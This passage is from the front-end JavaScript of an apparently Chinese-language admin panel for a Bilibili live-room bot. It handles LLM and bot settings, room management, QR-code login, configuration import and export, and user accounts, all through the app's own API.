                // roomConfig 可能尚未加载，直接取房间配置
                let llm = roomConfig.value?.llm;
                if (!llm) {
                    try {
                        const res = await fetch(`/api/rooms/${selectedRoom.value.room_id}/config`, {credentials: 'include'});
                        if (res.ok) {
                            const data = await res.json();
                            if (data && !data.error) llm = data.llm;
                        }
                    } catch(e) { /* fallback to global */ }
                }
                // 编辑房间配置时确保 roomConfig 有 llm 字段
                if (llm && !roomConfig.value?.llm && roomConfig.value) {
                    roomConfig.value.llm = JSON.parse(JSON.stringify(llm));
                }
                if (llm) {
                    llmEnabled.value = llm.enabled ?? false;
                    llmProvider.value = llm.provider || 'openai';
                    llmBaseUrl.value = llm.base_url || '';
                    llmModel.value = llm.model || '';
                    llmWakeWord.value = llm.wake_word || 'ayabot';
                    llmTemp.value = llm.temperature ?? 0.7;
                    llmTopP.value = llm.top_p ?? 0.9;
                    llmMaxTokens.value = llm.max_tokens ?? 150;
                    llmPrompt.value = llm.system_prompt || '';
                    llmApiKeyReal.value = llm.api_key || '';
                    llmApiKey.value = llm.api_key ? '********' : '';
                    if (llm.context) {
                        ctxEnabled.value = llm.context.enabled ?? true;
                        ctxMode.value = llm.context.mode || 'isolated';
                        ctxContent.value = llm.context.content || 'llm_only';
                        ctxMaxMsg.value = llm.context.max_messages ?? 10;
                    }
                    return;
                }
            }
            try {
                const res = await fetch('/api/llm_config', {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) return;
                const data = await res.json();
                llmEnabled.value = data.enabled;
                llmProvider.value = data.provider;
                llmBaseUrl.value = data.base_url;
                llmModel.value = data.model;
                llmWakeWord.value = data.wake_word || 'ayabot';
                llmTemp.value = data.temperature ?? 0.7;
                llmTopP.value = data.top_p ?? 0.9;
                llmMaxTokens.value = data.max_tokens ?? 150;
                llmPrompt.value = data.system_prompt;
                llmApiKeyReal.value = data.api_key || '';
                if (data.has_api_key) {
                    llmApiKey.value = '********';
                }
                if (data.context) {
                    ctxEnabled.value = data.context.enabled;
                    ctxMode.value = data.context.mode;
                    ctxContent.value = data.context.content;
                    ctxMaxMsg.value = data.context.max_messages;
                }
            } catch(e) { /* ignore */ }
        }
        async function saveLlmConfig() {
            llmSaveMsg.value = '';
            let roomMirrorWarn = '';   // 房间那份配置写失败时记在这里
            const body = {
                enabled: llmEnabled.value,
                provider: llmProvider.value,
                base_url: llmBaseUrl.value,
                model: llmModel.value,
                wake_word: llmWakeWord.value,
                temperature: llmTemp.value,
                top_p: llmTopP.value,
                max_tokens: llmMaxTokens.value,
                system_prompt: llmPrompt.value,
                context: {
                    enabled: ctxEnabled.value,
                    mode: ctxMode.value,
                    content: ctxContent.value,
                    max_messages: ctxMaxMsg.value,
                },
            };
            if (llmApiKey.value && llmApiKey.value !== '********') {
                body.api_key = llmApiKey.value;
            }
            // 如果在房间内，同时保存到房间配置
            if (selectedRoom.value) {
                try {
                    const roomBody = JSON.parse(JSON.stringify(roomConfig.value || {}));
                    roomBody.llm = JSON.parse(JSON.stringify(body));
                    const res2 = await fetch(`/api/rooms/${selectedRoom.value.room_id}/config`, {
                        method: 'POST', headers: {'Content-Type':'application/json'},
                        credentials: 'include', body: JSON.stringify(roomBody),
                    });
                    if (res2.ok) {
                        // 更新内存中的 roomConfig
                        if (roomConfig.value) roomConfig.value.llm = JSON.parse(JSON.stringify(body));
                    } else {
                        // 全局保存成功了、房间那份没写进去 → 重启后房间还是用旧配置，
                        // 用户会以为「AI 设置没生效」。必须显式告警，不能 best-effort 吞掉。
                        roomMirrorWarn = '房间配置写入失败（重启后可能仍是旧设置）';
                    }
                } catch(e) {
                    roomMirrorWarn = '房间配置写入失败：' + e.message;
                }
            }
            try {
                const res = await fetch('/api/llm_config', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify(body),
                });
                if (res.status === 401) {
                    loggedIn.value = false;
                    llmSaveMsg.value = '会话已过期，请重新登录';
                    llmSaveOk.value = false;
                    return;
                }
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                if (data.ok) {
                    // 全局写成功了，但房间那份失败 → 不能说「已保存」，
                    // 否则用户重启房间后发现 AI 设置没生效，会当成功能坏了。
                    llmSaveMsg.value = roomMirrorWarn ? ('⚠️ 全局已保存，但' + roomMirrorWarn)
                                                      : '已保存';
                    llmSaveOk.value = !roomMirrorWarn;
                    await loadLlmConfig();
                } else {
                    llmSaveMsg.value = data.error || '保存失败';
                    llmSaveOk.value = false;
                }
            } catch(e) {
                llmSaveMsg.value = '保存失败: ' + e.message;
                llmSaveOk.value = false;
            }
        }
        async function testLlm() {
            llmTestResp.value = '';
            if (!llmTestText.value) return;
            try {
                const res = await fetch('/api/llm_test', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({text: llmTestText.value}),
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) { llmTestResp.value = '测试失败'; return; }
                const data = await res.json();
                llmTestResp.value = data.reply || '(无回复)';
            } catch(e) {
                llmTestResp.value = '测试失败: ' + e.message;
            }
        }

        // 自动加载配置
        loadLlmConfig();
        loadGeneralConfig();
        loadRooms();
        loadAccounts();

        // ── 动态标题 ──
        document.title = 'Ayabot 直播间机器人';

        // ── General Config ──
        async function loadGeneralConfig() {
            try {
                const res = await fetch('/api/general_config', {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) return;
                const data = await res.json();
                if (data.error) return;
                cfgHost.value = data.web_ui?.host || '0.0.0.0';
                cfgPort.value = data.web_ui?.port || 19810;
                cfgRoomId.value = data.room_display_id || 0;
                cfgAnchorUid.value = data.anchor_uid || 0;
                cfgWelcomeCd.value = data.cooldown?.welcome_user_seconds ?? 600;
                cfgThanksCd.value = data.cooldown?.thanks_user_seconds ?? 10;
                cfgSendInterval.value = data.rate_limit?.send_interval_seconds ?? 1.2;
                cfgRetry.value = data.rate_limit?.retry_count ?? 2;
                cfgMaxQueue.value = data.rate_limit?.max_queue_size ?? 50;
                cfgReplyDelay.value = data.rate_limit?.reply_delay_seconds ?? 1.0;
                cfgWelcomeOn.value = data.features?.welcome_enabled ?? true;
                cfgThanksOn.value = data.features?.thanks_enabled ?? true;
                cfgBlindboxOn.value = data.features?.blindbox_enabled ?? true;
                cfgGuardOn.value = data.features?.guard_thanks_enabled ?? true;
                cfgConnectedMsg.value = data.features?.connected_message_enabled ?? false;
                cfgWelcomeTmpl.value = data.features?.welcome_template || '';
                cfgThanksTmpl.value = data.features?.thanks_template || '';
                cfgGuardCaptain.value = data.features?.guard_thanks_template_captain || '';
                cfgGuardCommander.value = data.features?.guard_thanks_template_commander || '';
                cfgGuardGovernor.value = data.features?.guard_thanks_template_governor || '';
                cfgGuardDefault.value = data.features?.guard_thanks_template_default || '';
                cfgConnMsg.value = data.features?.connected_message || '';
                cfgPeriodicOn.value = data.features?.periodic_message_enabled ?? true;
                cfgPeriodicInterval.value = data.features?.periodic_message_interval_seconds ?? 600;
                cfgPeriodicTmpl.value = data.features?.periodic_message_template || '';
            } catch(e) { /* ignore */ }
        }
        async function saveGeneralConfig() {
            cfgSaveMsg.value = '';
            try {
                const res = await fetch('/api/general_config', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({
                        web_ui: {
                            host: cfgHost.value,
                            port: cfgPort.value,
                        },
                        cooldown: {
                            welcome_user_seconds: cfgWelcomeCd.value,
                            thanks_user_seconds: cfgThanksCd.value,
                        },
                        rate_limit: {
                            send_interval_seconds: cfgSendInterval.value,
                            retry_count: cfgRetry.value,
                            max_queue_size: cfgMaxQueue.value,
                            reply_delay_seconds: cfgReplyDelay.value,
                        },
                        features: {
                            welcome_enabled: cfgWelcomeOn.value,
                            welcome_template: cfgWelcomeTmpl.value,
                            thanks_enabled: cfgThanksOn.value,
                            thanks_template: cfgThanksTmpl.value,
                            blindbox_enabled: cfgBlindboxOn.value,
                            guard_thanks_enabled: cfgGuardOn.value,
                            guard_thanks_template_captain: cfgGuardCaptain.value,
                            guard_thanks_template_commander: cfgGuardCommander.value,
                            guard_thanks_template_governor: cfgGuardGovernor.value,
                            guard_thanks_template_default: cfgGuardDefault.value,
                            connected_message: cfgConnMsg.value,
                            connected_message_enabled: cfgConnectedMsg.value,
                            periodic_message_enabled: cfgPeriodicOn.value,
                            periodic_message_interval_seconds: cfgPeriodicInterval.value,
                            periodic_message_template: cfgPeriodicTmpl.value,
                        },
                    }),
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                if (data.ok) {
                    // 说的是**真实**效果：以前这里永远写「已保存（重启后生效）」，
                    // 而这些开关只写到了根 config.yaml，房间读的是自己的那份 ——
                    // 重启也不会生效，用户只会觉得「改了没用 / 还在发欢迎」。
                    const n = data.applied_rooms || 0;
                    const hot = data.hot_rooms || 0;
                    const bad = (data.failed_rooms || []).length;
                    let msg = `✅ 已保存，并应用到 ${n} 个房间`;
                    if (hot) msg += `（${hot} 个正在运行的机器人立即生效）`;
                    else if (n) msg += '（机器人最多 15 秒内自动生效）';
                    const skipped = data.skipped_rooms || [];
                    if (skipped.length) {
                        const detail = skipped.map(s => `${s.room_id} 的 ${(s.keys || []).join('、')}`).join('；');
                        msg += `；以下房间单独定制过、没有被覆盖：${detail}`;
                    }
                    if (bad) msg += `；${bad} 个房间写入失败，见服务端日志`;
                    cfgSaveMsg.value = msg;
                    cfgSaveOk.value = bad === 0;
                } else {
                    cfgSaveMsg.value = '保存失败';
                    cfgSaveOk.value = false;
                }
            } catch(e) {
                cfgSaveMsg.value = '保存失败: ' + e.message;
                cfgSaveOk.value = false;
            }
        }

        // ── Room Management ──
        async function loadRooms() {
            try {
                const res = await fetch('/api/rooms', {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) return;
                const data = await res.json();
                rooms.value = data.rooms || [];
                allRooms.value = data.rooms || [];
                // 同步当前打开的详情页（凭证状态/心跳/崩溃信息需要实时反映）
                //
                // **必须整个替换，不能 Object.assign**。assign 只覆盖出现的键，
                // 服务端不再返回的字段会**留在旧对象上**：一旦出现过
                // `gift_issue` / `stats_issue` / `conn_issue` / `stale_heartbeat`，
                // 问题修好之后红条也永远摘不掉（用户以为「修了半天没修好」）。
                if (selectedRoom.value) {
                    const fresh = (data.rooms || []).find(x => x.room_id === selectedRoom.value.room_id);
                    if (fresh) selectedRoom.value = { ...fresh };
                }
            } catch(e) { /* ignore */ }
        }
        async function createRoom() {
            if (!newRoomUid.value) { createRoomMsg.value = '请填写主播 UID'; createRoomOk.value = false; return; }
            if (!newRoomDisplayId.value) { createRoomMsg.value = '请填写直播间号'; createRoomOk.value = false; return; }
            creatingRoom.value = true;
            createRoomMsg.value = '';
            try {
                const body = {
                    anchor_uid: newRoomUid.value,
                };
                if (newRoomName.value) {
                    body.room_name = newRoomName.value;
                } else if (newRoomAnchorName.value && !newRoomAnchorName.value.startsWith('(') && newRoomAnchorName.value !== '查询中...') {
                    body.room_name = newRoomAnchorName.value;
                }
                if (newRoomPort.value && newRoomPort.value !== 8001) body.port = newRoomPort.value;
                if (newRoomDisplayId.value) body.room_display_id = newRoomDisplayId.value;
                const res = await fetch('/api/rooms', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify(body),
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                const data = await res.json();
                if (data.ok) {
                    createRoomMsg.value = `✅ 房间 ${data.room_id} 创建成功！`;
                    createRoomOk.value = true;
                    showCreateRoom.value = false;
                    const softWarns = [];
                    // 关联 B站 账号
                    if (newRoomAccount.value) {
                        try {
                            const r = await fetch(`/api/rooms/${data.room_id}/config`, {
                                method: 'POST',
                                headers: {'Content-Type':'application/json'},
                                credentials: 'include',
                                body: JSON.stringify({account_uid: newRoomAccount.value}),
                            });
                            if (!r.ok) softWarns.push('B站账号关联失败');
                        } catch(e) { softWarns.push('B站账号关联失败'); }
                    }
                    // 应用预设模板
                    if (newRoomLlmTemplate.value || newRoomBotTemplate.value) {
                        const tplRes = await fetch('/api/templates', {credentials: 'include'});
                        const tplData = await tplRes.json();
                        const body = {};
                        if (newRoomLlmTemplate.value) {
                            const tpl = (tplData.llm_templates || []).find(t => t.name === newRoomLlmTemplate.value);
                            if (tpl) body.llm = tpl.config;
                        }
                        if (newRoomBotTemplate.value) {
                            const tpl = (tplData.bot_templates || []).find(t => t.name === newRoomBotTemplate.value);
                            // 新版模板带签文/关键词/冷却限流，老模板只有扁平的 features
                            if (tpl) Object.assign(body, window.AyabotBotTpl.toSaveBody(tpl.config));
                        }
                        if (Object.keys(body).length) {
                            const r = await fetch(`/api/rooms/${data.room_id}/config`, {
                                method: 'POST',
                                headers: {'Content-Type':'application/json'},
                                credentials: 'include',
                                body: JSON.stringify(body),
                            });
                            if (!r.ok) softWarns.push('预设模板套用失败');
                        }
                    }
                    // 房间本身建好了，但上面两步是 best-effort：失败了要说清楚，
                    // 不能一律报「创建成功」让人以为模板/账号都配好了。
                    if (softWarns.length) {
                        createRoomMsg.value = `⚠️ 房间 ${data.room_id} 已创建，但：`
                            + softWarns.join('、') + '（可在房间内重新设置）';
                        createRoomOk.value = false;
                    }
                    newRoomUid.value = 0;
                    newRoomName.value = '';
                    newRoomPort.value = 8001;
                    newRoomDisplayId.value = 0;
                    newRoomAccount.value = '';
                    newRoomLlmTemplate.value = '';
                    newRoomBotTemplate.value = '';
                    await loadRooms();
                } else {
                    createRoomMsg.value = '❌ ' + (data.error || '创建失败');
                    createRoomOk.value = false;
                }
            } catch(e) {
                createRoomMsg.value = '❌ 创建失败: ' + e.message;
                createRoomOk.value = false;
            } finally {
                creatingRoom.value = false;
            }
        }
        async function startRoom(roomId) {
            if (startingRooms.value.has(roomId)) return;
            if (!confirm(`确定启动房间 ${roomId}？`)) return;
            startingRooms.value = new Set([...startingRooms.value, roomId]);
            try {
                const res = await fetch(`/api/rooms/${roomId}/start`, {
                    method: 'POST', credentials: 'include',
                });
                if (!res.ok) {
                    // 后端会把原因放在 {"error": "..."} 里（比如配置写错的字段名）。
                    // 以前直接把原始 JSON 截 80 字塞进 alert，用户看到的是
                    // {"error":"配置文件 C:\Users\...  —— 关键信息全被截掉了。
                    const txt = await res.text();
                    let msg = txt;
                    try { msg = JSON.parse(txt).error || txt; } catch (_) {}
                    throw new Error(msg);
                }
                let warn = '';
                try { warn = (await res.json()).persist_warning || ''; } catch (_) {}
                await loadRooms();
                // 「下次启动自动恢复」没记住时必须说出来：否则用户下次打开软件
                // 看到房间是停的，会当成「机器人意外关闭」。
                if (warn) alert(warn);
            } catch(e) { alert('启动失败: ' + e.message); }
            finally {
                const s = new Set(startingRooms.value);
                s.delete(roomId);
                startingRooms.value = s;
            }
        }
        async function stopRoom(roomId) {
            if (!confirm(`确定停止房间 ${roomId}？`)) return;
            try {
                const res = await fetch(`/api/rooms/${roomId}/stop`, {
                    method: 'POST', credentials: 'include',
                });
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json().catch(() => ({}));
                // 期望状态没落盘时**必须说出来**：那意味着守护进程/重启后
                // 这个房间还会自己跑起来（用户看到的就是「点了停止还在发弹幕」）。
                if (data && data.persist_warning) alert(data.persist_warning);
                await loadRooms();
                // **停完要看一眼结果**：以前不管停没停成都只刷新列表，
                // 机器人其实是子进程/孤儿进程时用户完全不知情，只看到「还在发弹幕」。
                const rr = (rooms.value || []).find(r => r.room_id === roomId);
                if (rr && rr.status === 'running') {
                    alert('⚠️ 已经发出停止指令，但这个房间**仍在运行**。\n\n'
                        + '常见原因：同一份目录开了第二个 Ayabot（会各自管一个机器人）、'
                        + '或者进程没能退出。\n请再点一次停止；仍然不行就关掉所有 Ayabot '
                        + '窗口后在任务管理器里结束残留的 Ayabot / python 进程。');
                }
            } catch(e) { alert('停止失败: ' + e.message); }
        }
        async function deleteRoom(roomId, name) {
            if (!confirm(`⚠️ 确定删除房间「${name || roomId}」（${roomId}）？\n\n这会停止服务并删除礼物/弹幕/上舰的**全部历史数据**。\n数据库会先备份到 data/deleted_rooms/（只保留最近 10 份）。`)) return;
            try {
                const res = await fetch(`/api/rooms/${roomId}`, {
                    method: 'DELETE', credentials: 'include',
                });
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                // 后端会把备份路径（或「没备份」的原因）放在 message 里 ——
                // 这是用户唯一一次能看到「后悔药在哪」的机会，必须显式告知。
                const data = await res.json().catch(() => ({}));
                editingRoom.value = null;
                roomConfig.value = null;
                await loadRooms();
                if (data && data.message) alert(data.message);
            } catch(e) { alert('删除失败: ' + e.message); }
        }
        async function editRoomConfig(roomId) {
            editingRoom.value = roomId;
            roomConfig.value = null;
            roomSaveMsg.value = '';
            try {
                const res = await fetch(`/api/rooms/${roomId}/config`, {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                if (data.error) throw new Error(data.error);
                roomConfig.value = data;
                // 确保 keyword_reply 存在（优先从 features 读取，兼容旧格式）
                const kr = data.keyword_reply || data.features?.keyword_reply;
                if (kr) {
                    roomConfig.value.keyword_reply = JSON.parse(JSON.stringify(kr));
                    roomConfig.value.keyword_reply.rules = (kr.rules || []).map(r => ({
                        ...r,
                        keywordsStr: (r.keywords || []).join(", "),
                        allowedUidsStr: (r.allowed_uids || []).join(", "),
                    }));
                } else {
                    roomConfig.value.keyword_reply = {enabled: false, cooldown: 30, rules: []};
                }
                if (!roomConfig.value.custom_fortunes) {
                    roomConfig.value.custom_fortunes = {daiji: "", zhongji: "", xiaoji: "", moji: "", xiong: "", daxiong: ""};
                }
                if (!roomConfig.value.features) roomConfig.value.features = {};
                // 转换 UID 欢迎模板 dict → entries 数组
                const wtfu = roomConfig.value.features.welcome_templates_for_uids || {};
                roomConfig.value.features.welcome_templates_for_uids_entries = Object.entries(wtfu).map(([uid, tmpl]) => ({uid: Number(uid), template: tmpl}));
                // 确保大航海欢迎模板存在
                if (!roomConfig.value.features.guard_welcome_templates) {
                    roomConfig.value.features.guard_welcome_templates = {captain: "", commander: "", governor: ""};
                }
            } catch(e) { alert('加载配置失败: ' + e.message); }
        }
        async function saveRoomConfig() {
            if (!roomConfig.value || !editingRoom.value) return;
            roomSaveMsg.value = '';
            const body = JSON.parse(JSON.stringify(roomConfig.value));
            if (body.keyword_reply && body.keyword_reply.rules) {
                body.keyword_reply.rules = body.keyword_reply.rules.map(r => ({
                    ...r,
                    keywords: r.keywordsStr ? r.keywordsStr.split(/[,，]\s*/).filter(Boolean) : [],
                    keywordsStr: undefined,
                    allowed_uids: r.allowedUidsStr ? r.allowedUidsStr.split(/[,，]\s*/).map(s => Number(s.trim())).filter(n => !isNaN(n)) : null,
                    allowedUidsStr: undefined,
                }));
            }
            // 转换 UID 欢迎 entries → dict
            if (body.features && body.features.welcome_templates_for_uids_entries) {
                const wtfu = {};
                for (const entry of body.features.welcome_templates_for_uids_entries) {
                    if (entry.uid && entry.template) wtfu[entry.uid] = entry.template;
                }
                body.features.welcome_templates_for_uids = Object.keys(wtfu).length ? wtfu : null;
                delete body.features.welcome_templates_for_uids_entries;
            }
            try {
                const res = await fetch(`/api/rooms/${editingRoom.value}/config`, {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify(body),
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                if (data.ok) {
                    // 告诉用户改动**有没有真的生效**。
                    // 以前这里永远只说「已保存」，而运行中的机器人拿的是构造时的
                    // 配置快照，保存完照旧发欢迎 —— 用户判定「改了没用」。
                    const hot = data.hot_applied;
                    roomSaveMsg.value = hot === 'instant'
                        ? '✅ 已保存，并对正在运行的机器人立即生效'
                        : (hot === 'pending'
                            ? '✅ 已保存（机器人最多 15 秒内自动生效）'
                            : '✅ 已保存（房间没在运行，下次启动生效）');
                    roomSaveOk.value = true;
                    await loadRooms();
                } else {
                    roomSaveMsg.value = '❌ 保存失败';
                    roomSaveOk.value = false;
                }
            } catch(e) {
                roomSaveMsg.value = '❌ ' + e.message;
                roomSaveOk.value = false;
            }
        }

        // ── B站 扫码登录 ──
        async function startBiliLogin() {
            biliLoginState.value = 'loading';
            biliLoginError.value = '';
            if (biliPollTimer) { clearInterval(biliPollTimer); biliPollTimer = null; }
            try {
                const res = await fetch('/api/bili_login/start', {
                    method: 'POST', credentials: 'include',
                });
                if (!res.ok) throw new Error('请求失败');
                const data = await res.json();
                if (!data.ok) throw new Error(data.error || '生成二维码失败');
                biliQrImage.value = data.qr_image;
                biliSessionId.value = data.session_id;
                biliLoginState.value = 'waiting';
                // 开始轮询
                biliPollTimer = setInterval(pollBiliLogin, 2000);
            } catch(e) {
                biliLoginError.value = e.message;
                biliLoginState.value = 'error';
            }
        }
        async function pollBiliLogin() {
            if (!biliSessionId.value) return;
            try {
                const res = await fetch('/api/bili_login/status?session_id=' + biliSessionId.value, {
                    credentials: 'include',
                });
                if (!res.ok) return;
                const data = await res.json();
                if (data.state === 'done') {
                    biliLoginState.value = 'done';
                    if (biliPollTimer) { clearInterval(biliPollTimer); biliPollTimer = null; }
                } else if (data.state === 'scanned') {
                    biliLoginState.value = 'scanned';
                } else if (data.state === 'timeout') {
                    biliLoginState.value = 'timeout';
                    if (biliPollTimer) { clearInterval(biliPollTimer); biliPollTimer = null; }
                } else if (data.state === 'error') {
                    biliLoginError.value = data.message || '登录失败';
                    biliLoginState.value = 'error';
                    if (biliPollTimer) { clearInterval(biliPollTimer); biliPollTimer = null; }
                }
            } catch(e) { /* ignore */ }
        }
        async function saveBiliLogin() {
            biliLoginState.value = 'saving';
            try {
                const res = await fetch('/api/bili_login/save', {
                    method: 'POST',
                    credentials: 'include',
                    headers: {'Content-Type':'application/json'},
                    body: JSON.stringify({session_id: biliSessionId.value}),
                });
                if (!res.ok) throw new Error('保存失败');
                const data = await res.json();
                if (data.ok) {
                    // 服务正在重启，自动登出
                    setTimeout(() => { loggedIn.value = false; }, 2000);
                } else {
                    biliLoginError.value = data.error || '保存失败';
                    biliLoginState.value = 'error';
                }
            } catch(e) {
                biliLoginError.value = '保存失败: ' + e.message;
                biliLoginState.value = 'error';
            }
        }

        // ── Download helper ──
        async function downloadUrl(url, filename) {
            try {
                const res = await fetch(url, {credentials: 'include'});
                if (!res.ok) { const txt = await res.text(); throw new Error(txt.slice(0,80)); }
                const blob = await res.blob();
                const a = document.createElement('a');
                a.href = URL.createObjectURL(blob);
                a.download = filename;
                a.click();
                URL.revokeObjectURL(a.href);
            } catch(e) { alert('下载失败: ' + e.message); }
        }
        async function downloadJson(url, filename) {
            try {
                const res = await fetch(url, {credentials: 'include'});
                if (!res.ok) { const txt = await res.text(); throw new Error(txt.slice(0,80)); }
                const data = await res.json();
                const blob = new Blob([JSON.stringify(data, null, 2)], {type:'application/json'});
                const a = document.createElement('a');
                a.href = URL.createObjectURL(blob);
                a.download = filename;
                a.click();
                URL.revokeObjectURL(a.href);
            } catch(e) { alert('导出失败: ' + e.message); }
        }
        function importJsonFile(promptLabel, apiUrl, onSuccess) {
            const input = document.createElement('input');
            input.type = 'file';
            input.accept = '.json,application/json';
            input.onchange = async () => {
                const file = input.files[0];
                if (!file) return;
                try {
                    const text = await file.text();
                    const data = JSON.parse(text);
                    const res = await fetch(apiUrl, {
                        method: 'POST', headers: {'Content-Type':'application/json'},
                        credentials: 'include', body: JSON.stringify(data),
                    });
                    if (!res.ok) throw new Error((await res.text()).slice(0,80));
                    const ret = await res.json();
                    if (ret.ok === false) throw new Error(ret.error || '导入失败');
                    alert('✅ 导入成功');
                    if (onSuccess) onSuccess();
                } catch(e) { alert('❌ 导入失败: ' + e.message); }
            };
            input.click();
        }

        // ── Restart ──
        async function restartService() {
            restartMsg.value = '';
            restartOk.value = false;
            try {
                const res = await fetch('/api/restart', {
                    method: 'POST',
                    credentials: 'include',
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                const data = await res.json();
                if (data.ok) {
                    restartMsg.value = '服务正在重启...';
                    restartOk.value = true;
                    // 重启后自动登出（web 也重启了）
                    setTimeout(() => { loggedIn.value = false; }, 2000);
                } else {
                    restartMsg.value = data.error || '重启失败';
                    restartOk.value = false;
                }
            } catch(e) {
                restartMsg.value = '重启失败: ' + e.message;
                restartOk.value = false;
            }
        }

        // ── Change Password ──
        function openChangePwd() {
            showUserMenu.value = false;
            showChangePwd.value = true;
            changePwdOld.value = '';
            changePwdNew.value = '';
            changePwdConfirm.value = '';
            changePwdNewUser.value = loginUser.value;
            changePwdMsg.value = '';
            changePwdOk.value = false;
            changingPwd.value = false;
        }
        async function doChangePwd() {
            // 从 DOM 读取（id 选择器最可靠）
            const oldPwd = (document.getElementById('inpOldPwd')?.value || '').trim();
            const newPwd = (document.getElementById('inpNewPwd')?.value || '').trim();
            const confirmPwd = (document.getElementById('inpCfmPwd')?.value || '').trim();
            if (!oldPwd || !newPwd) { changePwdMsg.value = '请填写当前密码和新密码'; changePwdOk.value = false; return; }
            if (newPwd.length < 4) { changePwdMsg.value = '密码至少4位'; changePwdOk.value = false; return; }
            if (newPwd !== confirmPwd) {
                changePwdMsg.value = '两次输入的密码不一致';
                changePwdOk.value = false;
                return;
            }
            if (!changePwdNewUser.value) { changePwdMsg.value = '请输入用户名'; changePwdOk.value = false; return; }
            changePwdMsg.value = '';
            changingPwd.value = true;
            try {
                const body = {old_password: oldPwd, new_password: newPwd};
                if (changePwdNewUser.value !== loginUser.value) {
                    body.new_username = changePwdNewUser.value;
                }
                const res = await fetch('/api/user/password', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify(body),
                });
                const data = await res.json();
                if (data.ok) {
                    changePwdMsg.value = '✅ 密码已修改';
                    changePwdOk.value = true;
                    if (data.new_username) {
                        loginUser.value = data.new_username;
                    }
                    if (mustResetPwd.value) {
                        mustResetPwd.value = false;
                        changePwdMsg.value = '✅ 密码已修改，即将进入管理后台...';
                        setTimeout(() => {
                            showChangePwd.value = false;
                            loadLlmConfig();
                            loadGeneralConfig();
                            loadRooms();
                            loadAccounts();
                            loadUsers();
                            loadTemplates();
                        }, 1000);
                    } else {
                        setTimeout(() => { showChangePwd.value = false; }, 1500);
                    }
                } else {
                    changePwdMsg.value = '❌ ' + (data.error || '修改失败');
                    changePwdOk.value = false;
                    changingPwd.value = false;
                }
            } catch(e) {
                changePwdMsg.value = '❌ ' + e.message;
                changePwdOk.value = false;
                changingPwd.value = false;
            }
        }

        // ── Admin User Management ──
        async function loadAdminUsers() {
            try {
                const res = await fetch('/api/admin/users', {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) return;
                const data = await res.json();
                const users = data.users || {};
                const list = [];
                for (const [uname, info] of Object.entries(users)) {
                    list.push({username: uname, ...info});
                }
                adminUsers.value = list;
            } catch(e) { /* ignore */ }
        }
        function openAddUser() {
            editingUser.value = null;
            userFormUsername.value = '';
            userFormPassword.value = '';
            userFormRole.value = 'user';
            userFormRooms.value = [];
            showUserForm.value = true;
            userFormMsg.value = '';
            showUserRoomDropdown.value = false;
        }
        function editUser(u) {
            editingUser.value = u;
            userFormUsername.value = u.username;
            userFormPassword.value = '';
            userFormRole.value = u.role || 'user';
            userFormRooms.value = [...(u.allowed_rooms || [])];
            showUserForm.value = true;
            userFormMsg.value = '';
            showUserRoomDropdown.value = false;
        }
        function toggleUserRoom(roomId) {
            const idx = userFormRooms.value.indexOf(roomId);
            if (idx >= 0) userFormRooms.value.splice(idx, 1);
            else userFormRooms.value.push(roomId);
        }
        async function saveUserForm() {
            if (!userFormUsername.value) { userFormMsg.value = '请填写用户名'; userFormOk.value = false; return; }
            if (!editingUser.value && !userFormPassword.value) { userFormMsg.value = '请填写密码'; userFormOk.value = false; return; }
            savingUserForm.value = true;
            userFormMsg.value = '';
            try {
                let res;
                if (editingUser.value) {
                    const body = {role: userFormRole.value, allowed_rooms: userFormRooms.value};
                    if (userFormPassword.value) body.password = userFormPassword.value;
                    res = await fetch(`/api/admin/users/${editingUser.value.username}`, {
                        method: 'PUT',
                        headers: {'Content-Type':'application/json'},
                        credentials: 'include',
                        body: JSON.stringify(body),
                    });
                } else {
                    res = await fetch('/api/admin/users', {
                        method: 'POST',
                        headers: {'Content-Type':'application/json'},
                        credentials: 'include',
                        body: JSON.stringify({
                            username: userFormUsername.value,
                            password: userFormPassword.value,
                            role: userFormRole.value,
                            allowed_rooms: userFormRooms.value,
                        }),
                    });
                }
                const data = await res.json();
                if (data.ok) {
                    userFormMsg.value = '✅ 保存成功';
                    userFormOk.value = true;
                    showUserForm.value = false;
                    editingUser.value = null;
                    await loadAdminUsers();
                } else {
                    userFormMsg.value = '❌ ' + (data.error || '保存失败');
                    userFormOk.value = false;
                }
            } catch(e) {
                userFormMsg.value = '❌ ' + e.message;
                userFormOk.value = false;
            } finally {
                savingUserForm.value = false;
            }
        }
        async function deleteUser(username) {
            if (!confirm(`确定删除用户「${username}」？`)) return;
            try {
                const res = await fetch(`/api/admin/users/${username}`, {
                    method: 'DELETE', credentials: 'include',
                });
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                await loadAdminUsers();
            } catch(e) { alert('删除失败: ' + e.message); }
        }

        // ── User Management (legacy, kept for backward compat) ──
        const streamers = ref([]);
        const allRooms = ref([]);
        const showStreamerForm = ref(null); // null | 'add' | 'edit'
        const editStreamerUser = ref('');
        const editStreamerPass = ref('');
        const editStreamerRooms = ref([]);
